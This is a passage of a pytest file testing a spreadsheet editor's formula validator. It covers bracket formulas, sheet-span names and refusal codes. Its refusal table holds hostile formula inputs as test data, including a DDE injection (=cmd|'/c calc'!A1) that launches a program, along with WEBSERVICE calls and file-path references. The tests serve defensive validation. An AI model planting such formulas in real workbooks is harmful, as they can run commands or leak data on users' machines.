        prepare_formula("=#X+" + "T[a]+" * 80 + "1")
    assert "bracket groups" not in str(refused.value)


def test_honest_bracket_formulas_pass():
    """Structured references, nested ones over twenty columns, 64 of the nested form, a
    string of 200 brackets after a few references, and a string full of [ after a quoted
    sheet name holding " (a plain count flipped there and refused it)."""
    nested = ",".join(f"T[[#This Row],[C{i}]]" for i in range(64))
    check_operations([{"op": "set_values", "start": "A1",
                       "values": [["=" + "+".join(["T[a]"] * 64)],
                                  ['="' + "[" * 200 + '"'],
                                  ["=SUM(T1[[#Headers],[A]])"],
                                  ["=SUM(" + nested + ")"],
                                  ['=T[a]&T[b]&T[c]&"' + "[" * 200 + '"'],
                                  ["='a\"b'!A1&\"" + "[" * 8_000 + '"']]}])


@pytest.mark.parametrize("sheets, formula", [
    (["C"], "='C:x.xlsx'!A1"),            # the first end is a sheet, the last is not
    (["A"], "='A:Nope.2026'!A1"),
    (["Budget.2026"], "='A:Budget.2026'!A1"),   # the last end is a sheet, the first is not
    # Names compare by the writer's own rule: ASCII letters ignoring case, nothing else.
    (["C", "\u00df.xlsx"], "='C:SS.XLSX'!A1"),
    (["C", "k.xlsx"], "='C:\u212a.xlsx'!A1"),
])
def test_a_span_needs_both_ends_as_sheets(sheets, formula):
    """MUTATION: accept a span when either end is a sheet - red; compare the names with
    str.casefold - red (the last two rows)."""
    ops = [{"op": "add_sheet", "name": name} for name in sheets]
    with pytest.raises(WorkbookOperationError, match=r"A1: the formula refers to a file path"):
        _new(*ops, {"op": "set_values", "start": "A1", "values": [[formula]]})


def test_a_span_matches_ascii_letters_in_any_case():
    edit = _new({"op": "add_sheet", "name": "a"}, {"op": "add_sheet", "name": "Budget.2026"},
                {"op": "set_values", "start": "A1",
                 "values": [["=SUM('A:BUDGET.2026'!A1)"]]})
    assert _book(edit.data).active["A1"].value == "=SUM('A:BUDGET.2026'!A1)"


# ---- refusal codes for a caller that words them itself ---------------------------------------

@pytest.mark.parametrize("value, code, name", [
    ('=WEBSERVICE("x")', "refused_function", "WEBSERVICE"),
    ("=_xlfn._xlfn.WEBSERVICE(A1)", "refused_function", "WEBSERVICE"),
    ("=LET(x,1,x)", "unencoded_function", "LET"),
    ("=SUM(", "formula_invalid", ""),
    ("=", "formula_empty", ""),
    ("=SUMME(A1;A2)", "semicolon", ""),
    ("=A1*1,19", "decimal_comma", ""),
    ("=[1]S!A1", "another_workbook", ""),
    ("='C:\\x\\b.xlsx'!A1", "file_path", ""),
    ("=cmd|'/c calc'!A1", "dde_link", ""),
    ("=HYPERLINK(A1)", "hyperlink_target", ""),
    ("=@A1", "at_operator", ""),
    ("=SUM\u200b(A1)", "hidden_character", ""),
    ("x" * 32768, "text_too_long", ""),
    ("a\x01b", "control_character", ""),
    (10 ** 309, "number_too_large", ""),
# Short ids: pytest puts the id into PYTEST_CURRENT_TEST, and Windows' putenv refuses a
# variable over 32767 characters, which the 32768-character text alone would pass.
], ids=["webservice", "prefixed-webservice", "let", "unbalanced", "empty", "semicolon",
        "decimal-comma", "another-workbook", "file-path", "dde-link", "hyperlink", "at-operator",
        "hidden-character", "text-too-long", "control-character", "number-too-large"])
def test_a_refused_value_names_its_code_cell_and_function(value, code, name):
    """`WorkbookOperationError.code` says why a value was refused, `.cell` where and `.name`
    which function, so a caller words it in its own language; the English text stays the
    model's. MUTATION: raise a plain ValueError at the formula policy again - red (code
    "other")."""
    with pytest.raises(WorkbookOperationError) as refused:
        check_operations([{"op": "set_values", "start": "C4", "values": [[value]]}])
    error = refused.value
    assert (error.code, error.cell, error.name) == (code, "C4", name), str(error)
    assert error.code in WorkbookOperationError.CODES


def test_every_refusal_code_in_the_source_is_in_the_vocabulary():
    """A code raised anywhere in the editor is one of `CODES`; anything that is not about one
    written value is "other" with no cell."""
    import re
    src = (REPO / "vaf/core/workbook_edit.py").read_text(encoding="utf-8")
    raised = set(re.findall(r'_Refusal\(\s*"([a-z_]+)"', src))
    assert raised and raised <= set(WorkbookOperationError.CODES), raised - set(WorkbookOperationError.CODES)
    with pytest.raises(WorkbookOperationError) as refused:
        check_operations([{"op": "nope"}])
    assert (refused.value.code, refused.value.cell, refused.value.name) == ("other", "", "")


def test_a_refusal_found_in_the_worker_keeps_its_code_and_cell():
    """The worker answers a refusal it found (a value written into a merge) with its code and
    cell, checked like every field of an answer. MUTATION: drop the code from the worker's
    answer - red (out of protocol)."""
    with pytest.raises(WorkbookOperationError, match="inside the merged cells A1:B1") as refused:
        _new({"op": "format", "range": "A1:B1", "merge": True},
             {"op": "set_values", "start": "B1", "values": [["x"]]})
    assert (refused.value.code, refused.value.cell, refused.value.index) == ("merged_cell", "B1", 1)


@pytest.mark.parametrize("field, value", [("code", "invented"), ("cell", "../x"), ("name", "<b>"),
                                          ("code", 3)])
def test_a_refusal_answer_out_of_vocabulary_ends_the_worker(monkeypatch, field, value):
    """A worker that parsed a hostile file cannot hand on a code, a cell or a name of another
    shape: the answer is out of protocol. MUTATION: accept any code in the pool - red."""
    real = workbook_pool._Worker.ask

    def ask(worker, request, package=None, limit=workbook_worker.FRAME_MAX, more=None):
        answer = real(worker, request, package, limit)
        if isinstance(answer, dict) and answer.get("error") == "operation":
            answer = {**answer, field: value}
        return answer

    monkeypatch.setattr(workbook_pool._Worker, "ask", ask)
    with pytest.raises(RuntimeError, match="the workbook reader answered out of protocol"):
        _new({"op": "format", "range": "A1:B1", "merge": True},
             {"op": "set_values", "start": "B1", "values": [["x"]]})
